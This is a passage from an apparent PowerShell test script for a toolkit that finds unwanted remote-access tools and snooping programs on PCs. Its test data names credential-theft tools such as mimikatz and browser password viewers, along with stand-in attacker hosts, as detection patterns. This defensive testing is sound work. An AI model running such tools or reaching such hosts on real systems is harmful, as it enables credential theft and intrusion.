Assert-Equal "$([regex]::Matches($l, '<script').Count) $($l.Contains("script-src 'sha256-$([Convert]::ToBase64String($sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($js))))'")) $($l -match 'https?://')" '1 True False' 'report: one script with its fingerprint, nothing from the internet'
# Far too much for one page: lists are cut and say so
$x = & $whole 'Triage' 60 'Red' $false @(); $many = 'a long line with many words about something that happened here ' * 3
$x.Tools = @(1..12 | ForEach-Object { [pscustomobject]@{ Key = "t$_"; Name = "Tool $_"; Severity = 'High'; Trusted = $false; Why = $many } }); $x.Story = @(1..9 | ForEach-Object { "2026-08-12 19:4${_}: $many" })
$x.Findings = @(1..30 | ForEach-Object { [pscustomobject]@{ Severity = 'High'; Category = 'Protection'; Title = "Finding $_ $many"; Detail = ''; Fix = $null } }); $x.Sessions = @(1..40 | ForEach-Object { [pscustomobject]@{ Tool = 'Tool 1'; Start = '2026-08-12 19:44'; Who = "$_ $many"; How = '' } })
$l = New-JobReport -Results @($x)
Assert-Equal "$($l -match '<li><span>and 36 more</span>') $([regex]::Matches($l, '<li>').Count -lt 25)" 'True True' 'report: a huge job is cut to one page and says so'
Assert-Equal ([bool](Import-CompanyInfo -ConfigDir (Join-Path $root 'config')).reportTo) $true 'company.json: loads'
$r = New-AbuseReport -Clients @([pscustomobject]@{ CallbackHost = 'bad.example'; CallbackPort = '8041'; ClientId = 'abc'; SessionId = 's1'; SessionType = 'Access' }) -Downloads @([pscustomobject]@{ Tool = 'screenconnect'; Name = 'Inv.exe'; Sha256 = 'FF'; From = 'https://bad.example/i' })
Assert-Equal ($r -match 'screenconnect\.com/report-abuse' -and $r -match 'bad\.example:8041' -and $r -match 'SHA256\s+: FF' -and $r -match 'registrar') $true 'abuse report: server, client, file, own domain'
Assert-Equal (New-AbuseReport) '' 'abuse report: nothing to report'

# 32. Browsers. The Chromium sample is a real record of an extension loaded from a folder.
Import-Module (Join-Path $root 'lib\RMMToolkit.Browser.psm1') -Force -DisableNameChecking
$sample = { param($f) ConvertFrom-JsonText ([IO.File]::ReadAllText((Join-Path $root "tests\samples\$f"))) }
$o = & $sample 'chrome-preferences.json'
$x = @(ConvertFrom-ChromiumExtensions (Get-Node $o 'extensions') | Sort-Object Severity)
Assert-Equal @(ConvertFrom-ChromiumExtensions @{ opsettings = (Get-Node $o 'extensions' 'settings') }).Count 2 'browser: Opera keeps its extensions under another name'
Assert-Equal (@($x | ForEach-Object { "$($_.Name)|$($_.From)|$($_.Severity)" }) -join ' / ') 'Google Translate|the store| / |a folder on this PC|Medium' 'browser: extensions, without the ones that are part of the browser'
Assert-Equal "$($x[1].Path) $($x[1].Active) $($x[1].Added.ToUniversalTime().ToString('yyyy-MM-dd'))" 'C:\Users\Public\rmmtk-ext True 2026-12-25' 'browser: where it is and when it came'
Assert-Equal (@(ConvertFrom-ChromiumNotifications (Get-Node $o 'profile' 'content_settings' 'exceptions' 'notifications')) | ForEach-Object { $_.Name }) 'https://alerts.example.test:443' 'browser: only sites that are allowed'
$x = @(ConvertFrom-FirefoxExtensions (& $sample 'firefox-extensions.json'))
Assert-Equal (@($x | ForEach-Object { "$($_.Name)|$($_.From)|$($_.Severity)" }) -join ' / ') 'uBlock Origin|the store| / PDF Helper|file:///C:/Users/Public/h.xpi|Medium' 'browser: Firefox, unsigned extension stands out'
Assert-Equal "$(@(ConvertFrom-ChromiumExtensions $null).Count) $(@(ConvertFrom-ChromiumNotifications $null).Count) $(@(ConvertFrom-FirefoxExtensions $null).Count) $(Get-Node @{ a = 1 } 'a' 'b')" '0 0 0 ' 'browser: missing parts are fine'
$js = '{"a":{"x":{"s":1},"b":"}{\"1"},"p":{"n":{"https://a.test,*":{"m":"1","s":1, "t":[1,{"s":1}]},"q\u002Ar":{"s" : 1}},"n2":{"s":1}}}'
Assert-Equal (Edit-JsonMember $js 'p', 'n', 'https://a.test,*', 's' '1' '2') $js.Replace('"m":"1","s":1', '"m":"1","s":2') 'browser: changes one number and nothing else'
Assert-Equal (Edit-JsonMember $js 'p', 'n', 'q*r', 's' '1' '2') $js.Replace('"s" : 1', '"s" : 2') 'browser: escaped names and spaces'
foreach ($x in @('p', 'n', 'https://b.test,*', 's'), @('p', 'n'), @('a', 'b'), @('a', 'b', 's'), @('P', 'n', 'https://a.test,*', 's')) { Assert-Equal (Edit-JsonMember $js $x '1' '2') $null "browser: nothing to change at $($x -join '.')" }
Assert-Equal (Edit-JsonMember $js 'p', 'n', 'https://a.test,*', 's' '2' '1') $null 'browser: another value than expected is left alone'
foreach ($x in '', '[]', '{', '{"p":', '{"p":{"n":{"https://a.test,*":{"s":1') { Assert-Equal (Edit-JsonMember $x 'p', 'n', 'z', 's' '1' '2') $null "browser: broken settings '$x'" }
$big = '{"x":{' + ((1..20000 | ForEach-Object { "`"k$_`":{`"v`":[$_,{`"s`":1}]}" }) -join ',') + '},"p":{"s":1}}'; $sw = [Diagnostics.Stopwatch]::StartNew()
Assert-Equal "$((Edit-JsonMember $big 'p', 's' '1' '2').EndsWith('"p":{"s":2}}')) $($sw.Elapsed.TotalSeconds -lt 5)" 'True True' 'browser: large settings are quick'
$ud = 'C:\Users\Pat\AppData\Local\Google\Chrome\User Data'
$n = New-BrowserItem -Kind 'notifications' -Id 'https://a.test,*' -Name 'https://a.test'; $n.Browser = 'Chrome'; $n.Root = $ud; $n.File = "$ud\Default\Preferences"
Assert-Equal "$((New-NotifyFix $n).Kind) $((New-NotifyFix $n).On)" 'Notify False' 'browser: fix for a site'
$n.File = "$ud\Default\Secure Preferences"; Assert-Equal (New-NotifyFix $n) $null 'browser: only in the file that holds permissions'
$reg = @{ 'HKLM\SOFTWARE\Policies\Mozilla\Firefox\Extensions\Install' = @{ '1' = 'https://x.test/a.xpi' }; 'HKLM\SOFTWARE\Policies\Mozilla\Firefox\Homepage' = @{ URL = 'http://x.test'; Locked = 1 } }
Assert-Equal (& $sum (Get-BrowserPolicyFindings -Read $read -Hive HKLM)) 'Medium: Firefox installs an extension by itself: https://x.test/a.xpi (all users) / Medium: Firefox has a fixed start page: http://x.test (all users)' 'policies: Firefox'
$fin = & $res 'Triage' 60 'Red' $false @(); $fin | Add-Member Findings @([pscustomobject]@{ Fix = [pscustomobject]@{ Id = $fx; Final = $true } })
$g = Get-ToolkitGuide -Results @($fin, $pFx, $rFx) -Selected $null -Online 'Wi-Fi' -BootTime ([datetime]::MinValue)
Assert-Equal "$(@($g.Fixed | Where-Object { $_ }).Count) $($g.Cleaned)" "0 $fx" 'guide: a final fix is done but not offered for undo'

# 33. Programs that ran and are gone, and what is new since the last scan
Import-Module (Join-Path $root 'lib\RMMToolkit.History.psm1') -Force -DisableNameChecking
$t0 = [datetime]'2026-12-20 14:00'; $ftime = { param($t) [BitConverter]::GetBytes([long]$t.ToFileTime()) }
[byte[]]$data = @(0) * 60 + (& $ftime $t0) + @(0, 0, 0, 0)
$x = ConvertFrom-UserAssist '{7P5N40RS-N0SO-4OSP-874N-P0S2R0O9SN8R}\GrnzIvrjre\GrnzIvrjre.rkr' $data
Assert-Equal "$($x.Path) $($x.Time.ToString('HH:mm'))" 'C:\Program Files (x86)\TeamViewer\TeamViewer.exe 14:00' 'ran: UserAssist, moved letters, known folder and time'
Assert-Equal (@(ConvertFrom-UserAssist 'HRZR_PGYFRFFVBA' $data).Count) 0 'ran: UserAssist bookkeeping is no program'
$rr = { param($p, $t, $s, $prod = '', $comp = '') New-RunRecord $p $t $(if ($s -ne 'Prefetch') { 'Pat' } else { '' }) $s $prod $comp }
$dl = 'C:\Users\Pat\Downloads'
$runs = @(Merge-ProgramRuns @((& $rr "$dl\AnyDesk.exe" $t0 'bam'), (& $rr "$dl\anydesk.exe" $null 'MuiCache' 'AnyDesk' 'AnyDesk Software GmbH'), (& $rr 'ANYDESK.EXE' $t0.AddMinutes(5) 'Prefetch'), (& $rr 'WEBBROWSERPASSVIEW.EXE' $t0 'Prefetch'),
    (& $rr "$dl\Party_Invitation.exe" $t0 'bam'), (& $rr "$dl\notes.exe" $t0 'MuiCache' 'AnyDesk' 'AnyDesk Software GmbH'), (& $rr 'C:\Windows\notepad.exe' $t0 'bam'), (& $rr 'C:\Program Files\TeamViewer\TeamViewer.exe' $t0 'bam'), (& $rr "$dl\supremo.exe" $t0.AddDays(-90) 'bam')))
Assert-Equal "$($runs.Count) $(@($runs | Where-Object { $_.Name -eq 'AnyDesk.exe' }).Count) $($runs[0].Time.ToString('HH:mm')) $($runs[0].Users) $($runs[0].Company)" '7 1 14:05 Pat AnyDesk Software GmbH' 'ran: one line per program, newest time'
$gone = { param($p) $p -like '*TeamViewer*' }
$v = @(Get-RunVerdicts -Runs $runs -Index $cfg.Index -Watchlist $cfg.Watchlist -Since $t0.AddDays(-14) -Exists $gone)
Assert-Equal ((@($v | Where-Object Severity | ForEach-Object { "$($_.Severity) $($_.Category) $($_.Name)" }) | Sort-Object) -join ' / ') 'High Ran earlier notes.exe / High Snooping WEBBROWSERPASSVIEW.EXE / Low Ran earlier AnyDesk.exe / Medium Download Party_Invitation.exe' 'ran: password reader, renamed tool, deleted tool, deleted bait; nothing about notepad'
Assert-Equal (@($v | Where-Object { -not $_.Severity } | ForEach-Object { "$($_.Name) $($_.Source)" }) -join ',') 'TeamViewer.exe Remote tool run' 'ran: a tool that is still there only goes to the timeline'
Assert-Equal (@(Get-RunVerdicts -Runs $runs -Index $cfg.Index -Watchlist $cfg.Watchlist -Since $t0.AddDays(-14) -Exists $gone -Present 'anydesk' | Where-Object Severity | Where-Object Tool).Count) 0 'ran: tools found or removed by the toolkit are no news'
Assert-Equal (@(Get-RunVerdicts -Runs @(Merge-ProgramRuns @((& $rr 'C:\x\level.exe' $t0 'MuiCache' 'Level Editor' 'Some Games Ltd'))) -Index $cfg.Index -Watchlist $cfg.Watchlist -Since $t0.AddDays(-1) -Exists { $false }).Count) 0 'ran: another maker''s program with the same file name'
Assert-Equal "$(@(Merge-ProgramRuns $null).Count) $(@(Get-RunVerdicts -Index $cfg.Index -Watchlist $cfg.Watchlist -Since $t0).Count)" '0 0' 'ran: nothing recorded'
foreach ($n in 'WindowsSecurity_PIN.exe', 'Pin Tool.bat', 'Fake-Windows-Update.exe', 'MouseHiderGUI.exe', 'HideCursor.exe', 'ChromePass.exe', 'dControl.exe', 'HideUL.exe', 'mimikatz.exe', 'Passwords.EXE') { Assert-Equal ([bool](Get-HelperKind $n $cfg.Watchlist)) $true "helper: $n" }
foreach ($n in 'pintool.h', 'Password Tool.exe', 'WindowsUpdate.exe', 'WindowsUpdateAssistant.exe', 'Shipping.exe', 'PinPoint.exe', 'Defender.exe', 'netplwiz.exe', 'SecurityHealthSystray.exe', 'PasswordManager.exe', 'KeePass.exe') { Assert-Equal ([bool](Get-HelperKind $n $cfg.Watchlist)) $false "helper: not $n" }
foreach ($x in @('VIP_ECARD_INVITATION_rmm_v2.5.0.67_oid123.exe', 'msp360'), @('RMM.Agent.Launcher.exe', 'msp360'), @('FaronicsDeployAgent.exe', 'faronics')) { Assert-Equal (Find-RmmVendor -Signatures $cfg.Index -Text $x[0] -Field processes).key $x[1] "signature: $($x[0])" }
Assert-Equal ([bool](Find-RmmVendor -Signatures $cfg.Index -Text 'MSP360 Online Backup' -Field names)) $false 'signature: MSP360 backup is no remote tool'
foreach ($x in @('hbrm-x64.exe', 'processes', 'heartbeatrm'), @('C:\Program Files (x86)\HeartbeatRM\hbrm-updater-x64.exe', 'paths', 'heartbeatrm'), @('JumpCloud Agent', 'services', 'jumpcloud'), @('JumpCloud v1.0', 'names', 'jumpcloud'), @('C:\Program Files\JumpCloud\jumpcloud-agent.exe', 'paths', 'jumpcloud')) { Assert-Equal (Find-RmmVendor -Signatures $cfg.Index -Text $x[0] -Field $x[1]).key $x[2] "signature: $($x[0])" }
foreach ($x in 'JumpCloud Password Manager', 'JumpCloud Go') { Assert-Equal ([bool](Find-RmmVendor -Signatures $cfg.Index -Text $x -Field names)) $false "signature: $x is no remote tool" }

$mk = { param($sev, $cat, $title, [switch]$Past) New-Finding -Severity $sev -Category $cat -Title $title -Past:$Past }
$old = [pscustomobject]@{ Time = $t0.ToString('o'); Findings = @((& $mk High 'Typed command' 'Entered 2026-12-20 13:59: x'), (& $mk High 'Remote tool' 'AnyDesk: running'), (& $mk Info 'Sessions' 'x')) }
$now = @((& $mk High 'Typed command' 'Entered 2026-12-20 13:59: x' -Past), (& $mk Medium 'Startup' 'Startup entry new'), (& $mk Info 'New program' 'y'))
$c = Compare-WithEarlierScan -Findings $now -Earlier $old
Assert-Equal "$($c.Fresh) $($c.Gone) $(@($now | ForEach-Object { "$($_.Fresh)/$($_.Told)" }) -join ' ')" '1 1 False/True True/False False/False' 'compare: new, gone, and told before'
$old | Add-Member Parts @('Files', 'Browser'); $old.Findings = @((& $mk Low 'Browser' 'site'), (& $mk High 'Hiding' 'tool'), (& $mk Medium 'Startup' 'entry'))
$now = @((& $mk High 'Protection' 'off'), (& $mk Low 'Not checked' 'x')); $c = Compare-WithEarlierScan -Findings $now -Earlier $old -Parts @()
Assert-Equal "$($c.Fresh) $($c.Gone)" '1 1' 'compare: a fast scan does not call things gone that it did not look for'
$old.Parts = @(); $old.Findings = @(); $now = @((& $mk Low 'Browser' 'site'), (& $mk High 'Hiding' 'tool'), (& $mk Medium 'Startup' 'entry')); $c = Compare-WithEarlierScan -Findings $now -Earlier $old
Assert-Equal "$($c.Fresh) $($c.Gone)" '1 0' 'compare: and what it did not look for is not new in the next scan'
$now = @((& $mk High 'Typed command' 'z' -Past)); $c = Compare-WithEarlierScan -Findings $now
Assert-Equal "$([bool]$c) $($now[0].Fresh) $($now[0].Told)" 'False False False' 'compare: first scan'

# 34. Your own settings: kept apart from the toolkit's files
$cd = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-my-$([guid]::NewGuid().ToString('N'))"; Copy-Item (Join-Path $root 'config') $cd -Recurse
Assert-Equal "$(@((Get-MySettings -ConfigDir $cd).trustedTools).Count) $((Get-MySettings -ConfigDir $cd).company.name)" '0 ' 'settings: none yet'
foreach ($x in @(' https://Help.My-Msp.com:8040/x?y ', 'help.my-msp.com'), @('*.my-msp.com', '*.my-msp.com'), @('203.0.113.9:8041', '203.0.113.9')) { Assert-Equal (ConvertTo-HostEntry $x[0]) $x[1] "settings: reads '$($x[0])'" }
foreach ($x in 'help.my-msp.com', '*.my-msp.com', '*.support.my-msp.co.uk', '203.0.113.9', 'my-msp.screenconnect.com', 'instance-abc123-relay.screenconnect.com') { Assert-Equal (Test-HostEntry $x -Trusted) '' "settings: may trust $x" }
foreach ($x in '*', '*.com', '*.co.uk', '*.screenconnect.com', 'screenconnect.com', '*.duckdns.org', 'help', 'help.*.com', 'a b.com', '-x.com', '300.1.1.1', '.*', 'my-msp.com|evil', '') { Assert-Equal ([bool](Test-HostEntry $x -Trusted)) $true "settings: may not trust '$x'" }
Assert-Equal "$([bool](Test-HostEntry '*.evil.example')) $([bool](Test-HostEntry 'anydesk.com')) $([bool](Test-HostEntry 'relay.evil.example'))" 'True True False' 'settings: known-bad names one address'
foreach ($x in @('Account: pat@home.example', ''), @('pat@home.example', ''), @('relay-1a2b.net.anydesk.com', ''), @('wss://mesh.evil.example:443/agent.ashx', 'mesh.evil.example'), @('', '')) { Assert-Equal (Get-OwnRelay $x[0]) $x[1] "settings: address behind '$($x[0])'" }
$my = New-MySettings; $my.company.name = "K$([char]0xF6)nig IT"; $my.trustedTenantHosts = @('help.my-msp.com'); $my.trustedTools = @('teamviewer'); $my.knownBadHosts = @('evil.example')
Save-MySettings -ConfigDir $cd -Settings $my
$c2 = Import-ToolkitConfig -ConfigDir $cd
Assert-Equal "$((Import-CompanyInfo -ConfigDir $cd).name) $($c2.Watchlist.trustedTools -contains 'teamviewer') $(Test-HostListed 'help.my-msp.com' $c2.Watchlist.trustedTenantHosts -Trusted)" "K$([char]0xF6)nig IT True True" 'settings: saved, read and used'
Assert-Equal "$(Test-HostListed 'evil.example' $c2.Watchlist.knownBadHosts) $(Test-HostListed 'not-evil.example' $c2.Watchlist.knownBadHosts) $(Test-HostListed 'evilXexample' $c2.Watchlist.knownBadHosts)" 'True False False' 'settings: a known-bad address matches only itself'
Assert-Equal (@(Get-ChildItem $cd -Filter '*.tmp').Count) 0 'settings: no half file left'
$my.knownBadHosts = @('help.my-msp.com'); Assert-Equal (@(Test-MySettings $my) -match 'both lists').Count 1 'settings: an address can''t be yours and an attacker''s'
'{ "trustedTools": [ "nonsense" ] }' | Set-Content (Join-Path $cd 'my-settings.json')
Assert-Equal $(try { [void](Import-ToolkitConfig -ConfigDir $cd); 'no error' } catch { $_.Exception.Message -match 'nonsense' }) $true 'settings: unknown tool is reported'
'{ broken' | Set-Content (Join-Path $cd 'my-settings.json')
Assert-Equal $(try { [void](Import-ToolkitConfig -ConfigDir $cd); 'no error' } catch { $_.Exception.Message -match 'my-settings\.json' }) $true 'settings: a broken file is reported'
Remove-Item -LiteralPath $cd -Recurse -Force

# 35. Job file
Import-Module (Join-Path $root 'lib\RMMToolkit.JobFile.psm1') -Force -DisableNameChecking
foreach ($x in 'evidence\registry.reg', 'report.html', 'findings.csv', 'result.json') { Assert-Equal (Test-JobFileContent $x 100) $true "job file: with $x" }
foreach ($x in 'evidence\removed-files\Party.exe', 'evidence/removed-files/data.txt', 'evidence\program-folders.zip', 'x.ps1', 'x.lnk') { Assert-Equal (Test-JobFileContent $x 100) $false "job file: without $x" }
Assert-Equal (Test-JobFileContent 'big.txt' 90MB) $false 'job file: no huge files'
$jr = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-job-$([guid]::NewGuid().ToString('N'))"; $pc = $env:COMPUTERNAME; if (-not $pc) { $env:COMPUTERNAME = 'TESTPC' }
foreach ($x in @('a_triage_1', 0, $env:COMPUTERNAME), @('a_cleanup_2', -1, $env:COMPUTERNAME), @('a_triage_0', -30, $env:COMPUTERNAME), @('b_triage_1', 0, 'OTHER')) {
    [void](New-Item -ItemType Directory (Join-Path $jr "$($x[0])/evidence/removed-files") -Force)
    @{ Computer = $x[2]; Time = (Get-Date).AddDays($x[1]).ToString('o') } | ConvertTo-Json | Set-Content (Join-Path $jr "$($x[0])/result.json")
    'MZ' | Set-Content (Join-Path $jr "$($x[0])/evidence/removed-files/bad.exe"); 'reg' | Set-Content (Join-Path $jr "$($x[0])/evidence/x.reg")
}
$zf = Join-Path $jr 'job.zip'; $r = New-JobFile -OutputRoot $jr -Path $zf -Report '<p>Hello</p>'
$z = [IO.Compression.ZipFile]::OpenRead($zf)
Assert-Equal ((@($z.Entries | ForEach-Object { $_.FullName }) | Sort-Object) -join ' ') 'a_cleanup_2/evidence/x.reg a_cleanup_2/result.json a_triage_1/evidence/x.reg a_triage_1/result.json checksums.txt not-included.txt report.html' 'job file: this PC, this job, no programs'
$read = { param($n) $s = $z.GetEntry($n).Open(); $m = New-Object IO.MemoryStream; $s.CopyTo($m); $s.Dispose(); , $m.ToArray() }
$lines = [Text.Encoding]::UTF8.GetString((& $read 'checksums.txt')) -split '\r?\n' | Where-Object { $_ -match '^[0-9a-f]{64}  ' }
$h = [Security.Cryptography.SHA256]::Create()
Assert-Equal "$(@($lines).Count) $(@($lines | Where-Object { $a, $b = $_ -split '  ', 2; $a -eq ([BitConverter]::ToString($h.ComputeHash((& $read $b))) -replace '-', '') }).Count)" '6 6' 'job file: every checksum is right'
Assert-Equal "$($r.Files) $($r.LeftOut) $([Text.Encoding]::UTF8.GetString((& $read 'not-included.txt')) -match 'a_triage_1/evidence/removed-files/bad\.exe')" '4 2 True' 'job file: says what stayed behind'
$z.Dispose(); [void](New-JobFile -OutputRoot $jr -Path $zf); Assert-Equal "$(Test-Path $zf) $(Test-Path "$zf.tmp")" 'True False' 'job file: replaces an older one'
$none = Join-Path $jr 'none'; [void](New-Item -ItemType Directory $none); Assert-Equal $(try { [void](New-JobFile -OutputRoot $none -Path (Join-Path $jr 'n.zip')); 'no error' } catch { $_.Exception.Message }) 'There are no results on this PC yet.' 'job file: nothing to save'
Remove-Item -LiteralPath $jr -Recurse -Force; $env:COMPUTERNAME = $pc

# 35a. Two functions of the same name in different modules: the one loaded last would silently win
Assert-Equal (@(Get-ChildItem (Join-Path $root 'lib') -Filter *.psm1 | Select-String -Pattern '^function ([\w-]+)' | ForEach-Object { $_.Matches[0].Groups[1].Value } | Group-Object | Where-Object { $_.Count -gt 1 } | ForEach-Object { $_.Name }) -join ',') '' 'modules: every function name exists once'

# 35b. Store apps start through an empty file that points at the program
$hex = { param($text) $b = [byte[]](3, 0, 0, 0) + [Text.Encoding]::Unicode.GetBytes($text); for ($i = 0; $i -lt $b.Count; $i += 16) { $row = $b[$i..([math]::Min($i + 15, $b.Count - 1))]; "{0:x4}:  {1}  {2}" -f $i, (($row | ForEach-Object { $_.ToString('x2') }) -join ' '), 'M.i.r.' } }
$real = 'C:\Program Files\WindowsApps\Sample.App_1.2_x64__abc\Service.exe'
Assert-Equal (ConvertFrom-AppAlias (@('Reparse Tag Value : 0x8000001b', 'Reparse Data Length: 0x00000182', 'Reparse Data:') + (& $hex "Sample.App_abc`0Sample.App_abc!App`0$real`0" + "0`0"))) $real 'store app: the program behind its start file'
Assert-Equal "$(ConvertFrom-AppAlias (& $hex "x`0x!y`0C:\Users\Pat\evil.exe`0"))$(ConvertFrom-AppAlias (& $hex "x`0C:\Program Files\WindowsApps\a\..\..\evil.exe`0"))$(ConvertFrom-AppAlias @('Error: not a reparse point'))$(ConvertFrom-AppAlias $null)" '' 'store app: a pointer to anywhere else is not believed'
$now = Get-Date; Assert-Equal "$((Get-AutostartRating $real $now.AddYears(-1) 'NotSigned' $now.AddDays(-30)).Severity)|$((Get-AutostartRating $real $now 'NotSigned' $now.AddDays(-30)).Severity)|$((Get-AutostartRating 'C:\Users\Pat\AppData\Local\Microsoft\WindowsApps\x.exe' $now.AddYears(-1) 'NotSigned' $now.AddDays(-30)).Severity)|$((Get-AutostartRating $real $now 'HashMismatch' $now.AddDays(-30)).Severity)" '|Low|Medium|Medium' 'store app: signed as a whole; a real program in the user''s folder is still reported'

# 35c. A zip the visitor left is judged by the names in it
$wz = (Import-ToolkitConfig -ConfigDir (Join-Path $root 'config')).Watchlist
$zd = Join-Path ([IO.Path]::GetTempPath()) "zip-$PID"; [void](New-Item -ItemType Directory "$zd/in/HideUL" -Force); foreach ($n in 'HideUL.exe', 'HideUL_x64.exe', 'notes.txt') { 'x' | Set-Content "$zd/in/HideUL/$n" }
Compress-Archive -Path "$zd/in/HideUL" -DestinationPath "$zd/Backup.zip" -Force; 'no zip' | Set-Content "$zd/broken.zip"
$z = Get-ZipVerdict @(Get-ZipNames "$zd/Backup.zip") $wz
Assert-Equal "$($z.Kind.Category) $($z.Items.Count) $($z.Items -contains 'HideUL.exe')" 'Hiding 2 True' 'zip: helper programs inside are found by name'
Assert-Equal "$(@(Get-ZipNames "$zd/broken.zip").Count) $(@(Get-ZipNames "$zd/missing.zip").Count) $($null -eq (Get-ZipVerdict @() $wz)) $($null -eq (Get-ZipVerdict @('site/index.html.js', 'src/app.js', 'setup.exe', 'HideUL/') $wz))" '0 0 True True' 'zip: a broken one, an empty one and normal content say nothing'
Assert-Equal "$((Get-ZipVerdict @('mail/Invoice.pdf.exe') $wz).Kind.What)" 'Program that pretends to be a document' 'zip: a program that pretends to be a document'
Remove-Item -LiteralPath $zd -Recurse -Force


# 45. Several scans in one job: the later one counts when it looked back further, and what is said about a finding shows up
$at45 = { param($min, $story, $sessions, $findings, $days) [pscustomobject]@{ Tool = 'Triage'; Time = (Get-Date).AddMinutes(-$min).ToString('o'); Verdict = 'Amber'; DryRun = $false; Targets = @(); Instances = @(); Tools = @(); Findings = @($findings); Story = @($story); Days = $days; NextStep = ''; SummaryPath = 'C:\x\r.html'
    Sessions = @($sessions | ForEach-Object { $p = $_ -split '\|'; [pscustomobject]@{ Tool = $p[0]; Who = $p[1]; Start = $p[2]; How = ''; Kind = 'Visit' } }) } }
$f45 = @('Tool that hides', 'Something else' | ForEach-Object { [pscustomobject]@{ Severity = 'High'; Category = 'Hiding'; Title = $_; Detail = ''; Fix = $null } })
$one45 = & $at45 90 @('2026-12-10 09:00: short', 'b', 'c') @('ScreenConnect|Alpha|2026-12-10 09:00', 'AnyDesk|Delta|2026-12-09 09:00') $f45 7
$two45 = & $at45 60 @('2026-12-01 08:00: longer', 'b') @('ScreenConnect|Alpha|2026-12-01 08:00', 'ScreenConnect|Alpha|2026-12-10 09:00', 'ScreenConnect|Bravo|2026-12-02 08:00') $f45[0] 30
$three45 = & $at45 30 @('2026-12-10 09:00: later') @('ScreenConnect|Alpha|2026-12-10 09:00', 'ScreenConnect|Echo|2026-12-28 09:00') $f45[0] 7
$s = Get-JobSummary -Results @($one45, $two45, $three45)
Assert-Equal (@($s.Sessions | ForEach-Object { "$($_.Who) $($_.Start.Substring(5, 5)) $($_.Count)" } | Sort-Object) -join ', ') 'Alpha 12-01 2, Bravo 12-02 1, Delta 12-09 1, Echo 12-28 1' 'job: visitors come from the scan that looked back furthest, plus those that came later or used another tool'
Assert-Equal (@((Get-JobSummary -Results @($one45, $three45)).Sessions | ForEach-Object { $_.Who } | Sort-Object) -join ',') 'Alpha,Delta,Echo' 'report: a new visit after the first scan is in it'
Assert-Equal (@($s.Findings | ForEach-Object { "$($_.Title)=$($_.State)" }) -join ', ') 'Tool that hides=Open, Something else=Gone' 'report: what a later scan no longer finds is gone'
$html = New-JobReport -Results @($one45, $two45, $three45) -Marks @{ 'Hiding|Tool that hides' = 'done' } -Computer 'PC'
Assert-Equal "$($html -match 'Tool that hides')" 'False' 'report: a finding that was dealt with is not open'
Assert-Equal (Get-JobSummary -Results @($one45) -Marks @{ 'Hiding|Something else' = 'wrong' }).Findings[-1].State 'False alarm' 'report: a false alarm is called that'

# A shorter scan can't say that something older is gone
$old45 = (Get-Date).AddDays(-20).ToString('yyyy-MM-dd HH:mm'); $new45 = (Get-Date).AddDays(-3).ToString('yyyy-MM-dd HH:mm')
$x45 = { param($cat, $title, $detail) [pscustomobject]@{ Severity = 'Medium'; Category = $cat; Title = $title; Detail = $detail; Fix = $null } }
$all45 = @((& $x45 'Files' 'old file' "Modified $old45; SHA256 x"), (& $x45 'Files' 'new file' "Modified $new45; SHA256 x"), (& $x45 'Hiding' 'Tool, in a zip file: a.zip' "Contains x. Modified $old45; y"), (& $x45 'Startup' 'a' "Created $old45"))
$long45 = & $at45 60 @() @() $all45 30; $short45 = & $at45 30 @() @() @() 7
$s = Get-JobSummary -Results @($long45, $short45)
Assert-Equal (@($s.Findings | ForEach-Object { "$($_.Title)=$($_.State)$(if ($_.Unseen) { ' unseen' })" } | Sort-Object) -join ', ') 'a=Gone, new file=Gone, old file=Open unseen, Tool, in a zip file: a.zip=Open unseen' 'gone: only what the later scan could have seen'
$s = Get-JobSummary -Results @($long45, (& $at45 30 @() @() @() 30))
Assert-Equal @($s.Findings | Where-Object { $_.State -eq 'Gone' -and -not $_.Here }).Count 4 'gone: all of it, when the later scan looked back as far'
$short45 | Add-Member Parts @('Browser') -Force; $long45 | Add-Member Parts @('Files', 'Browser') -Force
Assert-Equal @((Get-JobSummary -Results @($long45, $short45)).Findings | Where-Object { $_.Unseen }).Count 3 'gone: not what a scan without the file search left out'
$short45.Parts = @('Files', 'Browser')
$c45 = Compare-WithEarlierScan -Findings $all45 -Earlier $short45 -Days 30
Assert-Equal "$($c45.Fresh) $(@($all45 | Where-Object { $_.Fresh } | ForEach-Object { $_.Title }) -join ',')" '2 new file,a' 'compare: older files are not new just because this scan looked back further'
Assert-Equal (Compare-WithEarlierScan -Findings @() -Earlier $long45 -Days 7).Gone 2 'compare: nor gone because it looked back less'

# 44. The improvement file: nothing in it may come from the PC
Import-Module (Join-Path $root 'lib/RMMToolkit.JobFile.psm1') -Force -DisableNameChecking; Import-Module (Join-Path $root 'lib/RMMToolkit.Improve.psm1') -Force -DisableNameChecking
$own44 = Get-OwnTexts $root
Assert-Equal (Get-OwnText 'ScreenConnect folder without a client that uses it: C:\Users\Zebra Quagga\x' $own44) 'ScreenConnect folder without a client that uses it: *' 'improvement: the sentence stays, the path goes'
Assert-Equal (Get-OwnText 'Folder: C:\Users\Zebra Quagga' $own44) 'Folder: *' 'improvement: what kind of thing it is stays'
Assert-Equal "$(Get-OwnText 'Zebra Quagga' $own44)$(Get-OwnText 'zebra@quagga.example, 10.1.2.3; \\QUAGGA-PC\c$' $own44)$(Get-OwnText 'Folder' $own44)" '***' 'improvement: everything else goes, single words as well'
Assert-Equal (Get-OwnText 'running now, runs from a folder any program can write to, zebra' $own44 -Words) 'running now, runs from a folder any program can write to, *' 'improvement: a list is looked up piece by piece'
Assert-Equal ((Get-ErrorCodes 'Zebra 12345: error 0x80070005 on 10.1.2.3, exit code 1603') -join ' ') '0x80070005 1603' 'improvement: only the codes of an error'

$d44 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-44-$([guid]::NewGuid().ToString('N'))"; $kit44 = Join-Path $d44 'kit'; $o44 = Join-Path $d44 'out'
[void][IO.Directory]::CreateDirectory("$kit44/config"); foreach ($x in 'rmm-signatures.json', 'ioc-watchlist.json', 'lolrmm-catalog.json') { Copy-Item (Join-Path $root "config/$x") "$kit44/config" }; Copy-Item (Join-Path $root '*.ps1') $kit44; Copy-Item (Join-Path $root 'lib') $kit44 -Recurse
$sum44 = 'AB' * 32; $now44 = (Get-Date).Date.AddHours(12)
$run44 = { param($name, $min, $tool, $verdict, $dry, $targets, $findings, $more = @{})
    $f = "$o44/ZEBRAPC_$($name)_$($now44.AddMinutes(-$min - 1).ToString('yyyyMMdd-HHmmss'))"; [void][IO.Directory]::CreateDirectory($f)
